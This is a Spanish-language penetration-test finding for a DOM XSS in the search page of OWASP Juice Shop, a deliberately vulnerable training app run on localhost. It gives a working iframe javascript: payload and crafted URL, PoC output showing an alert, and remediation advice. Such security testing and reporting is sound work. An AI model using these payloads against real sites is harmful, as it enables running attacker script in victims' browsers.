---
type: finding
target: juice-shop
slug: 03-xss-dom
class: xss
owasp: A03:2021 Injection
challenge: DOM XSS
severity: Medium
status: valid
created: 2026-12-22
---

# DOM XSS en la búsqueda

## Resumen
El frontend marca el término buscado como HTML de confianza (`bypassSecurityTrustHtml`, `search-result.component.ts:146`) y lo inserta con `innerHTML`.

## Ubicación
- **Endpoint:** `GET /#/search`
- **Parámetro / campo:** q (fragmento de la URL)
- **Precondición:** la víctima abre un enlace

## Pasos de reproducción
Con Juice Shop v20.5.0 en `http://localhost:3000`:
```bash
bash Projects/juice-shop/findings/poc/03-xss-dom.sh
```

Petición clave:
```http
http://localhost:3000/#/search?q=%3Ciframe%20src%3D%22javascript%3Aalert(%60xss%60)%22%3E
```

**Payload:**
```text
<iframe src="javascript:alert(`xss`)">
```

## Evidencia
Salida real de la PoC (`evidencia/03-xss-dom.txt`):
```text
CONTROL csxss123 -> sin ejecución
ATAQUE  <iframe src="javascript:alert(`xss`)"> -> alert("xss")
RETO DOM XSS: RESUELTO
```
- **Caido:** petición 535, registrada en la pestaña Findings. Es la búsqueda que lanza la página;
  el fragmento `#` no viaja al servidor. La prueba es el `alert` capturado.
- Al reproducirlo con `PROXY`, filtra tus peticiones con `req.raw.cont:"wapt-03"`.

## Impacto
Ejecución de JavaScript en el origen de la tienda con solo abrir un enlace. La PoC se limita a un `alert`.

## Qué no funciona
- El marcador `csxss123` no ejecuta nada (control).
- `curl` no sirve para confirmarlo: el fragmento `#` no llega al servidor.
- Un `<script>` insertado mediante `innerHTML` no se ejecuta; por eso se usa `<iframe>`.

## Por qué funciona
Angular limpia el HTML por defecto. El fallo aparece porque el código desactiva esa protección a propósito. Todo ocurre en el navegador.

## Remediación
Mostrar el término con interpolación normal de Angular (`{{ }}`), sin `bypassSecurityTrustHtml`. Añadir una CSP restrictiva.

## Validación
VERDICT: VALID
SEVERITY: Medium
CONFIDENCE: medium
REASONING: Revisados el script y la evidencia; el revisor no lo reprodujo por requerir navegador.
